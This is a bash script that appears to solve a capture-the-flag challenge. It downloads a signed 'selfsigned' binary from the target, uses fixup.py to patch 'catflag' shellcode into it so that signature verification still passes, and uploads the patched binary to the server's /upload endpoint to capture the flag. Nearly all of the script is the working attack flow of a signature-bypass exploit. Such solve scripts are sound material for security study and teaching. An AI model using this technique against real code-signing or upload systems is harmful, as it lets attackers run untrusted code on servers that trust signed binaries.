#!/bin/bash

set -ue

VENV_PATH="./venv"

# 1. Check if already in a virtual env (via $VIRTUAL_ENV variable)
if [ -z "$VIRTUAL_ENV" ]; then
    echo "Not currently in a virtual environment."

    # 2. If venv directory doesn't exist, create it
    if [ ! -d "$VENV_PATH" ]; then
        echo "Creating virtual environment..."
        python3 -m venv "$VENV_PATH"
    fi
    # Activate and install requirements
    source "$VENV_PATH/bin/activate"
    if [ -f "requirements.txt" ]; then
        echo "Installing dependencies..."
        pip install --upgrade pip
        pip install -r requirements.txt
    fi
else
    echo "Already running in virtual env: $VIRTUAL_ENV"
fi

ARCH=""
case "$(uname -m)" in
    amd64|x86_64)
        ARCH="amd64"
        ;;
    aarch64|arm64)
        ARCH="arm64"
        ;;
    *)
        echo "Unsupported architecture: $(uname -m)"
        exit 1
        ;;
esac
TOOL="./selfsigned-${ARCH}"

verifylocal() {
    # just run things locally
    ${TOOL} verify -p ./pubkey ${TOOL} 1>/dev/null 2>&1 || {
        echo "Pre-signed verification failed!"
        exit 1
    }

    dd if=/dev/zero of=.tmpdata bs=4096 count=1 >/dev/null 2>&1
    python fixup.py ${TOOL} .tmpdata
    if ! test -f ${TOOL}.patched ; then
        echo "Patched tool not written" >/dev/stderr
        exit 1
    fi

    ${TOOL} verify -p ./pubkey ${TOOL}.patched >/dev/null 2>&1 || {
        echo "Post-patch verification failed!"
        exit 1
    }
}

verifyremote() {
    local URL="${1}"

    # Remove trailing slash if present
    URL="${URL%/}"

    # Get the server architecture by fetching the main page
    echo "Determining server architecture..."
    SERVER_HTML=$(curl -s "${URL}/")

    # Extract architecture from HTML - it shows "running amd64" or "running arm64"
    SERVER_ARCH=$(echo "$SERVER_HTML" | grep -oP 'running \K[a-z0-9]+' || echo "")

    if [ -z "$SERVER_ARCH" ]; then
        echo "Failed to determine server architecture" >&2
        exit 1
    fi

    echo "Server architecture: $SERVER_ARCH"

    # Determine which binary and shellcode to use
    case "$SERVER_ARCH" in
        amd64)
            SELFSIGNED_BIN="selfsigned-amd64"
            SHELLCODE="catflag.amd64"
            ;;
        arm64)
            SELFSIGNED_BIN="selfsigned-arm64"
            SHELLCODE="catflag.arm64"
            ;;
        *)
            echo "Unsupported server architecture: $SERVER_ARCH" >&2
            exit 1
            ;;
    esac

    # Create temp directory
    TEMP_DIR=$(mktemp -d)
    trap "rm -rf $TEMP_DIR" EXIT
    echo "Using ${TEMP_DIR}"

    # Download the selfsigned binary matching server architecture
    echo "Downloading ${SELFSIGNED_BIN}..."
    curl -s "${URL}/${SELFSIGNED_BIN}" -o "${TEMP_DIR}/${SELFSIGNED_BIN}"

    if [ ! -f "${TEMP_DIR}/${SELFSIGNED_BIN}" ]; then
        echo "Failed to download ${SELFSIGNED_BIN}" >&2
        exit 1
    fi

    chmod +x "${TEMP_DIR}/${SELFSIGNED_BIN}"

    # Verify the downloaded binary using our local tool (it can verify any architecture)
    echo "Verifying downloaded binary locally..."
    ./selfsigned-${ARCH} verify -p ./pubkey "${TEMP_DIR}/${SELFSIGNED_BIN}" 1>/dev/null 2>&1 || {
        echo "Local verification of downloaded binary failed!" >&2
        exit 1
    }

    # Run fixup.py to patch the binary with the shellcode
    echo "Patching binary with shellcode..."
    python fixup.py "${TEMP_DIR}/${SELFSIGNED_BIN}" "${SHELLCODE}"

    if [ ! -f "${TEMP_DIR}/${SELFSIGNED_BIN}.patched" ]; then
        echo "Patched binary not created" >&2
        exit 1
    fi

    # Verify the patched binary using our local tool
    echo "Verifying patched binary locally..."
    ./selfsigned-${ARCH} verify -p ./pubkey "${TEMP_DIR}/${SELFSIGNED_BIN}.patched" >/dev/null 2>&1 || {
        echo "Local verification of patched binary failed!" >&2
        exit 1
    }

    # Upload the patched binary to the server
    echo "Uploading patched binary to server..."
    RESPONSE=$(curl -s -X POST "${URL}/upload" -F "file=@${TEMP_DIR}/${SELFSIGNED_BIN}.patched")

    # Extract the output from the response
    # The output is in a <div class="output">...</div> block
    OUTPUT=$(echo "$RESPONSE" | grep -oP '(?<=<div class="output">)[\s\S]*?(?=</div>)' || echo "")

    if [ -z "$OUTPUT" ]; then
        # Check if there's an error message
        ERROR=$(echo "$RESPONSE" | grep -oP '(?<=<div class="error">)[\s\S]*?(?=</div>)' || echo "")
        if [ -n "$ERROR" ]; then
            echo "Server returned error: $ERROR" >&2
            exit 1
        fi
        echo "No output received from server" >&2
        echo "Response: $RESPONSE" >&2
        exit 1
    fi

    echo "Server output:"
    echo "$OUTPUT"

    # Check if we got the flag
    if echo "$OUTPUT" | grep -q "CTF{"; then
        echo ""
        echo "FLAG CAPTURED!"
    fi
}

if [ -z "${1:-}" ] ; then
    verifylocal
else
    verifyremote "${1}"
fi
